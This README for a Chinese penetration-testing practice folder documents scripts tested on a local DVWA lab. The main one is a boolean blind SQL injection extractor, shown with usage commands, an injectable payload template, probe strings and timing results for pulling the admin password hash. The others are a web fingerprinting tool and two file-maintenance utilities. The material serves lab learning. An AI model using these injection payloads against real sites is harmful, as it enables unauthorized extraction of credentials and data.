# scripts —— 四个可跑的小工具

> 都是**纯标准库**，不用 `pip install`。在 `D:\Dev\PT` 下直接 `python scripts\<脚本>` 即可。
> 实测环境：Python 3.14.10 / Windows 11 / 靶机 `192.168.56.101`（DVWA，安全等级 low）。
> 后两个不打靶，是收工时用的。

| 脚本 | 干什么 | 实测结果 |
|---|---|---|
| [`blind_sqli.py`](blind_sqli.py) | 布尔盲注提取，二分 vs 线性 | 32 字符 242 请求 / 11 秒，取出 admin 的 md5 并与 `--expect` 比对通过 |
| [`fingerprint.py`](fingerprint.py) | favicon mmh3 + 响应头 + body 关键字 | DVWA 识别 `Apache/2.4.71` + DVWA；本地 favicon 算出 `mmh3=796817183` |
| [`check_tables.py`](check_tables.py) | 核对 Markdown 表格的列数 | 故意写坏一个表 → 报 `[2, 3, 3]`，返回码 1；D18 当天 16 个表格块全过 |
| [`apply_replacements.py`](apply_replacements.py) | 按清单定点替换，每处必须恰好命中一次 | 命中 0 次、命中 2 次都被挡下，文件不动 |

---

## 1. blind_sqli.py

### 用法

```bash
# DVWA（自动登录 + 自动把安全等级压到 low + 自动定位盲注页）
python scripts/blind_sqli.py \
  --url http://192.168.56.101/dvwa \
  --expr "(SELECT password FROM users WHERE user='admin')" \
  --expect 5f4dcc3b5aa765d61d8327deb882cf99

# 通用目标（自己给标记和 payload 模板）
python scripts/blind_sqli.py \
  --url "http://target/item?id=1&Submit=Submit" \
  --true-marker "exists" --false-marker "MISSING" \
  --expr "(SELECT password FROM users LIMIT 1)" --max-len 32
```

关键参数：

| 参数 | 作用 | 默认 |
|---|---|---|
| `--expr` | 要偷的 SQL 表达式 | 必填 |
| `--payload` | 模板，占位符 `{expr} {pos} {op} {value}` | `1' AND ASCII(SUBSTRING(({expr}),{pos},1)){op}{value}-- -` |
| `--charset` | 候选字符集 | 62 个（0-9a-zA-Z） |
| `--mode` | `binary` / `linear` | binary |
| `--sanity-true/false` | 恒真/恒假探针 | `1' AND '1'='1'-- -` / `1' AND '1'='2'-- -` |
| `--expect` | 取出后自动比对，不一致返回码 2 | 无 |

### 实测数据（记住这几个数字，比背结论有用）

| 场景 | 请求数 | 耗时 | 每字符 |
|---|--:|--:|--:|
| 二分 · charset 62 · 32 字符 | 242 | 11.0 s | 7.5 |
| 二分 · charset 36 · 32 字符 | 242 | 7.3 s | 7.5 |
| 线性 · charset 36 · 前 4 字符 | 43 | 1.1 s | 10.2 |

**为什么线性不是固定 36 次/字符**：它按字典顺序逐个试，成本 = **字符在字典里的位置**。`'5'` 是第 6 位就 6 次，`'f'` 第 16 位就 16 次，`'z'` 才 36 次；36 个字符平均 18 次。`admin` 的 md5 全是十六进制字符，所以平均只有 10 次——**用十六进制串测线性成本是偏乐观的**。

**为什么二分是 7.5 而不是 6**：理论下限是 `log₂36 ≈ 5.2`，取整 6；实际多出的 1~1.5 次是**等值校验**——二分在"字符不在字典里"时会收敛到邻近字符，不校验就会把结束符误读成一个正常字符。

### 内置的防呆

1. **sanity 探针**：先发一对恒真/恒假，确认"真/假"两个标记都能稳定复现，否则直接退出。这一步省掉的是"跑 200 个请求才发现判定条件写错"。
2. **两种标记都匹配不到时报错**，不会静默当成 False（否则会把页面报错当成"假"）。
3. **取到字符后做等值校验**，防上面说的收敛错误。

### 已知限制

- 只支持 GET 参数注入（DVWA blind 的 medium 是 POST，没做）。
- payload 模板默认 MySQL 语法（`ASCII/SUBSTRING`），换库要改 `--payload`。
- 单线程，没有并发（时间盲注那类目标本来也不该并发）。

> 踩过的坑：sanity 探针第一次写成 `1' AND '1'='1-- -`，**少一个引号导致 SQL 语法错**，返回 404。看起来像"恒真条件不成立"，实际是语句根本没执行——所以 404 不能当"逻辑假"用，必须先验证通道。

---

## 2. fingerprint.py

### 用法

```bash
python scripts/fingerprint.py http://192.168.56.101/dvwa http://192.168.56.101/
python scripts/fingerprint.py --json http://target/          # 机器可读，方便串到别处
python scripts/fingerprint.py --selftest                     # 验证 murmur3 实现
```

### 输出什么

1. **基础信息**：状态码、`Server`、`X-Powered-By`、`X-Jenkins`、关键 `Set-Cookie`、标题
2. **favicon**：`mmh3` 哈希 + `md5`，并给出可直接搜的 `http.favicon.hash:<值>`
3. **命中项**：每条都带证据字符串（Shiro / Spring Boot / Actuator / Tomcat / WebLogic / Struts2 / Nginx / IIS / PHP / ASP.NET / Jenkins / GitLab / DVWA / phpMyAdmin / WordPress / Fastjson）

### favicon 为什么要自己实现 mmh3

Shodan 的 `http.favicon.hash` 用的是 **MurmurHash3 x86_32 + base64(带换行)**。很多脚本依赖 `pip install mmh3`，靶场机器离线时装不上。这里用纯 Python 实现了一遍，并用三组标准向量自检：

```text
[OK] murmur3_32(b'')      = 0
[OK] murmur3_32(b'foo')   = -156908512
[OK] murmur3_32(b'hello') = 613153351
```

实测：本地静态服务里放 22 字节的 ICO → `mmh3=796817183`。

### 实测

| 目标 | 结果 |
|---|---|
| `http://192.168.56.101/dvwa` | `Apache/2.4.71 (Debian)` + 标题含 DVWA → 命中 DVWA |
| `http://192.168.56.101/` | Apache 默认页，无签名命中（正常） |
| 本地静态服务 | favicon 分支打通，`mmh3=796817183` |

### 已知限制

- 只做"单页 + favicon"，不爬站。
- 签名表是手写的 17 条，**命中靠字符串，误报率低但漏报率高**；漏了不代表安全。
- 带 WAF 的目标可能直接 403，脚本会如实报 `HTTP 403`，不做绕过。

---

## 3. check_tables.py

### 用法

```bash
python scripts/check_tables.py PROGRESS.md log/D18.md vulhub/s2-045/README.md
```

收工前对当天写过的 Markdown 跑一遍。行内代码里的竖线不算分隔符，围栏代码块里的内容不检查；哪个表格的各行列数不一样就列出来，返回码 1。

### 实测

故意写一个两列的表、最后一行多一列 → `第 1 行起的表格列数不一致，各行列数 [2, 3, 3]`，返回码 1。D18 当天的 5 个文件 16 个表格块全部一致。

---

## 4. apply_replacements.py

### 用法

```bash
python scripts/apply_replacements.py 清单.json
```

清单是 JSON 列表，每一项有 `file`、`old`、`new` 三个键。`old` 必须在文件里**恰好出现 1 次**；有一处不对，所有文件都不动，返回码 1。用来定点改 `PROGRESS.md` 里的一句话、README 里的一行。

### 实测

`old` 命中 0 次、命中 2 次两种情况都返回 1，目标文件原样未动；清单写成了对象而不是列表时返回 2 并提示；正常清单返回 0 并改写。

### 已知限制

- 计数都基于原文，先全部计数、再依次替换；两处 `old` 互相重叠时不要放进同一张清单。
- 只按 UTF-8 读写，保留文件原有的换行。

---

## 5. 下次可以加的（别现在加）

- `blind_sqli.py` 支持 POST / Cookie 注入点
- `fingerprint.py` 支持从 favicon 哈希反查（需要一份离线 hash 库）
- 两个脚本串起来：先指纹判断中间件，再选对应的 CVE 检查
